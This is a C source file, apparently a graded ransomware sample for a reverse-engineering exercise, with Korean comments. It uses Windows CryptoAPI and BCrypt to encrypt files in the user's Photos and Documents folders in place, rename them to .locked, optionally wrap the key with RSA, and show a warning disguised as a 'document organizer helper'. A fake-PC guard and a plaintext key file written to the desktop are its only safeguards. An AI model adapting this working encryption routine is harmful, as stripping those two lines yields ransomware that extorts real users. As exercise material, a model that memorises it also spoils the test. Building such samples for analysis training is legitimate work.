// 견본 5: 직접 만든 암호 대신 윈도우에 들어 있는 암호 함수로 잠근다. 실제 랜섬웨어 대부분이 쓰는 방식이다.
// 가짜 PC 밖에서는 움직이지 않는다(guard.h). 여기 암호는 장난감이 아니므로, 열쇠를 언제나 바탕 화면의 열쇠.txt에 그대로 남겨 되돌릴 수 있게 한다.
//   -DAPI=0 옛 함수(Crypt…) · 1 새 함수(BCrypt…)   -DALG=0 AES-256 · 1 3DES · 2 RC4(새 함수면 AES-256 GCM)
//   -DKEY=0 난수 · 1 시계 · 2 박힌 암호말   -DWRAP 열쇠를 공개 열쇠로 다시 잠가 파일 뒤에 붙인다   -DUNDO 잠근 뒤 스스로 모두 푼다
#include "guard.h"
#include <wincrypt.h>
#include <bcrypt.h>
#ifndef API
#define API 0
#endif
#ifndef ALG
#define ALG 0
#endif
#ifndef KEY
#define KEY 0
#endif
typedef unsigned char u8;
#define BIG 65536
static u8 g_buf[BIG + 600], g_key[32];
char g_pass[] = "zero-hour practice password", g_salt[] = "salt";
static const DWORD KEY_LEN = ALG == 1 ? 24 : ALG == 2 && API == 0 ? 16 : 32;

#if API == 0
static HCRYPTPROV g_prov;
static HCRYPTKEY g_cipher;
static const ALG_ID WHAT = ALG == 1 ? CALG_3DES : ALG == 2 ? CALG_RC4 : CALG_AES_256;
__attribute__((noinline)) void make_key(void) {
  CryptAcquireContextW(&g_prov, 0, 0, PROV_RSA_AES, CRYPT_VERIFYCONTEXT);
#if KEY == 0
  CryptGenKey(g_prov, WHAT, CRYPT_EXPORTABLE, &g_cipher);
#else
  HCRYPTHASH h;
  CryptCreateHash(g_prov, CALG_SHA_256, 0, 0, &h);
#if KEY == 1
  DWORD now = GetTickCount();
  CryptHashData(h, (u8 *)&now, 4, 0);
#else
  CryptHashData(h, (u8 *)g_pass, sizeof g_pass - 1, 0);
#endif
  CryptDeriveKey(g_prov, WHAT, h, CRYPT_EXPORTABLE, &g_cipher);
  CryptDestroyHash(h);
#endif
  u8 b[64];
  DWORD n = sizeof b;
  if (CryptExportKey(g_cipher, 0, PLAINTEXTKEYBLOB, 0, b, &n)) memcpy(g_key, b + 12, KEY_LEN);
}
// 잠그고 새 길이를 돌려준다. 채점에서 정답으로 쓰는 함수다.
__attribute__((noinline)) DWORD seal(u8 *p, DWORD n) {
  CryptEncrypt(g_cipher, 0, TRUE, 0, p, &n, BIG + 600);
  return n;
}
__attribute__((noinline)) DWORD unseal(u8 *p, DWORD n) {
  CryptDecrypt(g_cipher, 0, TRUE, 0, p, &n);
  return n;
}
#else
static BCRYPT_KEY_HANDLE g_cipher;
__attribute__((noinline)) void make_key(void) {
#if KEY == 0
  BCryptGenRandom(0, g_key, KEY_LEN, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
#elif KEY == 1
  DWORD s = GetTickCount();
  for (int i = 0; i < KEY_LEN; i++) s = s * 214013 + 2531011, g_key[i] = s >> 16;
#else
  BCRYPT_ALG_HANDLE m;
  BCryptOpenAlgorithmProvider(&m, BCRYPT_SHA256_ALGORITHM, 0, BCRYPT_ALG_HANDLE_HMAC_FLAG);
  BCryptDeriveKeyPBKDF2(m, (u8 *)g_pass, sizeof g_pass - 1, (u8 *)g_salt, 4, 50, g_key, KEY_LEN, 0);
#endif
  BCRYPT_ALG_HANDLE a;
  BCryptOpenAlgorithmProvider(&a, ALG == 1 ? BCRYPT_3DES_ALGORITHM : BCRYPT_AES_ALGORITHM, 0, 0);
  if (ALG == 2) BCryptSetProperty(a, BCRYPT_CHAINING_MODE, (u8 *)BCRYPT_CHAIN_MODE_GCM, sizeof BCRYPT_CHAIN_MODE_GCM, 0);
  BCryptGenerateSymmetricKey(a, &g_cipher, 0, 0, g_key, KEY_LEN, 0);
}
__attribute__((noinline)) DWORD seal(u8 *p, DWORD n) {
  ULONG got = 0;
#if ALG == 2
  u8 nonce[12] = "zero-hour!!";
  BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO f;
  BCRYPT_INIT_AUTH_MODE_INFO(f);
  f.pbNonce = nonce, f.cbNonce = 12, f.pbTag = p + n, f.cbTag = 16;
  BCryptEncrypt(g_cipher, p, n, &f, 0, 0, p, n, &got, 0);
  return got + 16;
#else
  u8 iv[16] = "zero-hour start";
  BCryptEncrypt(g_cipher, p, n, 0, iv, ALG == 1 ? 8 : 16, p, BIG + 600, &got, BCRYPT_BLOCK_PADDING);
  return got;
#endif
}
__attribute__((noinline)) DWORD unseal(u8 *p, DWORD n) {
  ULONG got = 0;
#if ALG == 2
  u8 nonce[12] = "zero-hour!!";
  BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO f;
  BCRYPT_INIT_AUTH_MODE_INFO(f);
  f.pbNonce = nonce, f.cbNonce = 12, f.pbTag = p + n - 16, f.cbTag = 16;
  BCryptDecrypt(g_cipher, p, n - 16, &f, 0, 0, p, n - 16, &got, 0);
#else
  u8 iv[16] = "zero-hour start";
  BCryptDecrypt(g_cipher, p, n, 0, iv, ALG == 1 ? 8 : 16, p, BIG, &got, BCRYPT_BLOCK_PADDING);
#endif
  return got;
}
#endif

#ifdef WRAP
// 공개 열쇠로 잠근 것은 짝이 되는 개인 열쇠로만 풀린다. 견본은 짝을 그 자리에서 만들고 버린다(열쇠.txt가 있어서 되돌리는 데는 지장이 없다).
static HCRYPTKEY g_pair;
__attribute__((noinline)) DWORD wrap_key(u8 *to) {
  HCRYPTPROV p;
  if (!g_pair && CryptAcquireContextW(&p, 0, 0, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) CryptGenKey(p, AT_KEYEXCHANGE, 1024 << 16, &g_pair);
  DWORD n = KEY_LEN;
  memcpy(to, g_key, n);
  CryptEncrypt(g_pair, 0, TRUE, 0, to, &n, 600);
  return n;
}
#endif

__attribute__((noinline)) void one_file(const WCHAR *path, int undo) {
  HANDLE h = CreateFileW(path, GENERIC_READ | GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
  if (h == INVALID_HANDLE_VALUE) return;
  DWORD n = 0, w;
  ReadFile(h, g_buf, BIG, &n, 0);
  n = undo ? unseal(g_buf, n) : seal(g_buf, n);
  SetFilePointer(h, 0, 0, FILE_BEGIN);
  WriteFile(h, g_buf, n, &w, 0);
#ifdef WRAP
  u8 t[600];
  WriteFile(h, t, wrap_key(t), &w, 0);
#endif
  SetEndOfFile(h);
  CloseHandle(h);
  WCHAR to[MAX_PATH];
  lstrcpyW(to, path);
  if (undo) to[lstrlenW(to) - 7] = 0; else lstrcatW(to, L".locked");
  MoveFileW(path, to);
}
static void folder(const WCHAR *dir, int undo) {
  WCHAR path[MAX_PATH];
  WIN32_FIND_DATAW f;
  lstrcpyW(path, dir);
  lstrcatW(path, undo ? L"*.locked" : L"*");
  HANDLE h = FindFirstFileW(path, &f);
  if (h == INVALID_HANDLE_VALUE) return;
  do {
    if (f.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
    lstrcpyW(path, dir);
    lstrcatW(path, f.cFileName);
    one_file(path, undo);
    Sleep(400);
  } while (FindNextFileW(h, &f));
  FindClose(h);
}
static void leave_key(void) {
  static const char head[] = "\xef\xbb\xbf연습용 견본이라 열쇠를 그대로 남깁니다: ";
  char hex[65];
  for (DWORD i = 0; i < KEY_LEN; i++) wsprintfA(hex + 2 * i, "%02x", g_key[i]);
  HANDLE h = CreateFileW(HOME L"Desktop\\열쇠.txt", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
  DWORD w;
  WriteFile(h, head, sizeof head - 1, &w, 0);
  WriteFile(h, hex, 2 * KEY_LEN, &w, 0);
  CloseHandle(h);
}
int WINAPI WinMain(HINSTANCE a, HINSTANCE b, LPSTR c, int d) {
  need_fake_pc();
  Sleep(1500);
  make_key();
  leave_key();
  folder(HOME L"Photos\\", 0);
  folder(HOME L"Documents\\", 0);
#ifdef UNDO
  folder(HOME L"Photos\\", 1);
  folder(HOME L"Documents\\", 1);
#endif
  MessageBoxW(0, L"윈도우의 암호 기능으로 사진과 문서를 잠갔습니다.\n\n(연습용 견본입니다. 시간을 되감아 열쇠를 찾아보세요.)", L"문서 정리 도우미", MB_ICONWARNING);
  return 0;
}
